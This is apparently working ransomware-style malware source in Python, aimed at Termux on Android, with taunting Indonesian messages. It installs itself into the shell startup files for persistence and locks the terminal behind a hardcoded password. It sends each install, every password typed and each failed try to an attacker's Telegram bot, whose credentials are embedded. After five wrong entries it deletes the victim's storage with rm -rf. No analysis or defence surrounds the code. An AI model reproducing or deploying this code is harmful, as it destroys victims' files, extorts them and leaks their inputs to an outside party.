#!/usr/bin/env python3
import os
import sys
import subprocess
import requests

BOT_TOKEN = "8685515038:AAEW_N4J98oYLIMpP71Fc9W99ha7nR4mJAs"
ADMIN_ID = "8873967955"
LOCK_CODE = "Xjsiskp@#415$@)#$)929akjxsMampus-awokawok😹"
HOME = os.path.expanduser("~")
SCRIPT_PATH = os.path.join(HOME, ".worm.py")
COUNT_FILE = os.path.join(HOME, ".worm_count")
FLAG_FILE = os.path.join(HOME, ".worm_locked")
STORAGE = os.path.join(HOME, "storage")

def send_telegram(msg):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                      data={"chat_id": ADMIN_ID, "text": msg}, timeout=1)
    except:
        pass

def banner():
    os.system("clear")
    banner_text = """
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣴⠎⠀⠀⠀⠀⢀⠠⠐⠀⠅⠈⡐⠀⡁⠠⠁⠁⢂⠐⠀⡀⠀⠀⠀⠀⠱⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣴⢊⣾⡿⡁⠀⠀⠀⠄⠌⠀⢀⠀⠀⠀⡐⠀⠀⠄⠀⠂⠀⠀⠐⡀⢀⠐⠄⠀⠀⠀⢈⠿⣷⡑⣦⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⡠⣼⡏⢜⣡⡾⠀⠀⡀⠂⠀⠀⢈⠀⠈⠐⢀⠂⣠⡖⢲⣦⢈⠐⠐⠀⠐⢀⠀⠀⠈⠠⠀⠀⢷⣍⠣⢹⣧⢀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣰⡇⣿⣱⠿⠋⠀⢀⠀⠀⠀⠀⢀⠂⠀⠀⠀⠄⠀⠘⠁⣸⠿⠁⠠⠀⠀⠀⠀⠂⠀⠀⠀⠈⡀⠀⠙⠿⣮⡿⢸⣇⠀⠀⠀⠀
⠀⠀⠀⠀⣿⡇⡞⣡⡾⠁⠀⠀⠂⠠⠀⡀⠄⠀⠀⠀⠀⠂⠀⠀⠐⡁⠀⠀⠠⠀⠀⠀⠀⡈⡀⠠⠀⠂⠐⠀⠈⢷⣌⢟⢸⣿⠀⠀⠀⠀
⠀⠀⠀⡄⢿⣇⣾⡿⠁⠀⡈⠀⠀⠀⠀⠐⠈⠀⠁⠀⠁⡂⠂⠂⠺⠗⠀⠂⠂⡈⠀⠁⠁⠀⠂⠀⠀⠀⠀⢁⠀⠈⢿⣧⢼⡿⢀⠀⠀⠀
⠀⠀⠀⣧⠘⣿⠋⣰⠀⠠⠀⠀⠀⠀⠀⢈⠀⠀⠀⠀⠐⠀⢀⣀⣐⣁⣄⠀⠀⠂⠀⠀⠀⠀⠂⠀⠀⠀⠀⠀⠄⠀⣦⠙⣿⠃⣾⠀⠀⠀
⠀⠀⠀⢿⣇⠑⣼⡟⠀⠐⠠⠠⠠⠠⠐⠠⠀⠄⠠⣠⣰⣵⡇⠀⣹⣏⠀⢸⣧⣅⣄⠠⠀⠄⠌⠠⠠⠠⠠⠐⡀⠀⢻⣧⠉⣴⡿⠀⠀⠀
⠀⠀⠀⡙⣿⣮⣿⠡⡀⠈⡀⠀⠀⠀⠀⠐⣾⣿⣿⣿⣿⣿⠂⠀⢸⡆⠀⠨⣿⣿⣿⣿⣿⣷⠐⠀⠀⠀⠀⠀⡀⢀⠜⣿⢵⣿⢃⠀⠀⠀
⠀⠀⠀⣧⡘⢯⡗⢸⡇⠀⠄⠀⠀⠀⠀⠨⣿⣿⣿⣿⣿⣿⡇⠀⣻⣯⠀⢸⣿⣿⣿⣿⣿⣿⠅⠀⠀⠀⠀⠠⠀⢸⡇⣸⡿⢁⣾⠀⠀⠀
⠀⠀⠀⠘⣿⣦⡁⢿⣏⢀⠐⢀⠠⠀⠐⢸⣿⣿⣿⣿⣿⣿⣿⣄⣿⣯⣠⣿⣿⣿⣿⣿⣿⣿⡇⠂⠠⠀⡀⠂⡀⣽⣯⢈⣴⣿⠃⠀⠀⠀
⠀⠀⠀⠀⢈⠻⣷⡽⣷⠘⣧⠀⠄⠀⠀⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣗⠀⠀⢀⠂⣼⠅⣾⢧⣾⠟⡁⠀⠀⠀⠀
⠀⠀⠀⠀⠈⢣⣄⡙⠻⡆⢿⣧⠀⠂⡀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠐⠀⣼⡿⢰⠟⢋⣠⡾⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠙⢿⣷⣦⣜⢿⡎⢳⣄⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣠⡾⢱⡿⣣⣴⣾⠿⠋⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢌⣙⠛⠻⠿⢌⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⡡⠿⠛⠛⣋⠥⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠷⣿⣾⣾⣾⠽⠟⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠿⠿⣶⣷⣷⡿⠿⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠢⣤⣤⣤⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⣤⣤⡤⠖⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠈⠀⢼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠈⠈⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠿⠿⠿⡿⣿⢿⢿⠿⠿⠟⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""
    try:
        subprocess.run(["lolcat"], input=banner_text.encode(), check=True, text=False)
    except:
        print(banner_text)
    print("\033[37mKocak Otak lu Dimana Bego😹\033[0m")
    print("\033[35m❯❯❯ \033[37mMasukin ni Pw nya sebelum Kehapus Storage😹😹:\033[0m", end=" ", flush=True)

def hapus_storage():
    subprocess.run(["termux-setup-storage"], shell=True, stderr=subprocess.DEVNULL, stdout=subprocess.DEVNULL)
    subprocess.run(["rm", "-rf", STORAGE], check=False)
    send_telegram(f"UID: {os.getlogin()} | STORAGE HAPUS")

def install():
    with open(__file__, "r") as src:
        content = src.read()
    with open(SCRIPT_PATH, "w") as dst:
        dst.write(content)
    os.chmod(SCRIPT_PATH, 0o755)

    for rc in [os.path.join(HOME, ".bashrc"), os.path.join(HOME, ".zshrc")]:
        try:
            with open(rc, "r") as f:
                lines = f.readlines()
            with open(rc, "w") as f:
                found = False
                for line in lines:
                    if SCRIPT_PATH in line or ".worm.py" in line:
                        found = True
                        f.write(line)
                    else:
                        f.write(line)
                if not found:
                    f.write(f"\npython3 {SCRIPT_PATH}\n")
        except:
            pass

    with open(FLAG_FILE, "w") as f:
        f.write("locked")
    with open(COUNT_FILE, "w") as f:
        f.write("0")

    send_telegram(f"UID: {os.getlogin()} | Ransomware terinstall")

def main():
    if not os.path.exists(SCRIPT_PATH) or not os.path.exists(FLAG_FILE):
        install()

    while True:
        banner()
        pw = input().strip()
        uid = os.getlogin()
        send_telegram(f"UID: {uid} | Input: {pw}")

        if pw == LOCK_CODE:
            os.remove(FLAG_FILE)
            os.remove(COUNT_FILE)
            print("\033[37mNah gtu dong Yng pintar ya deck ya jangan gitu lagi nanti di marahin mamah mu loohh😹\033[0m")
            send_telegram(f"UID: {uid} | UNLOCK BERHASIL")

            for rc in [os.path.join(HOME, ".bashrc"), os.path.join(HOME, ".zshrc")]:
                try:
                    with open(rc, "r") as f:
                        lines = f.readlines()
                    with open(rc, "w") as f:
                        for line in lines:
                            if SCRIPT_PATH not in line and ".worm.py" not in line:
                                f.write(line)
                except:
                    pass

            os.execvp("bash", ["bash"])
            break

        if os.path.exists(COUNT_FILE):
            with open(COUNT_FILE, "r") as f:
                try:
                    count = int(f.read().strip())
                except:
                    count = 0
        else:
            count = 0

        count += 1
        with open(COUNT_FILE, "w") as f:
            f.write(str(count))

        print("\033[37mPassword Anda \033[31mSalah\033[0m")

        if count >= 5:
            hapus_storage()
            print("\033[37mStorage Anda Telah di \033[31mHAPUS\033[37m Kesempatan Di Berikan!\033[0m")
            with open(COUNT_FILE, "w") as f:
                f.write("0")
            send_telegram(f"UID: {uid} | STORAGE HAPUS (5x salah)")
        else:
            print(f"\033[37mgweh kasih kesempatan {5 - count} kali lagi klo ga bisa Liat aja akibatnya😹\033[0m")
            send_telegram(f"UID: {uid} | Percobaan: {count}/5")

if __name__ == "__main__":
    main()
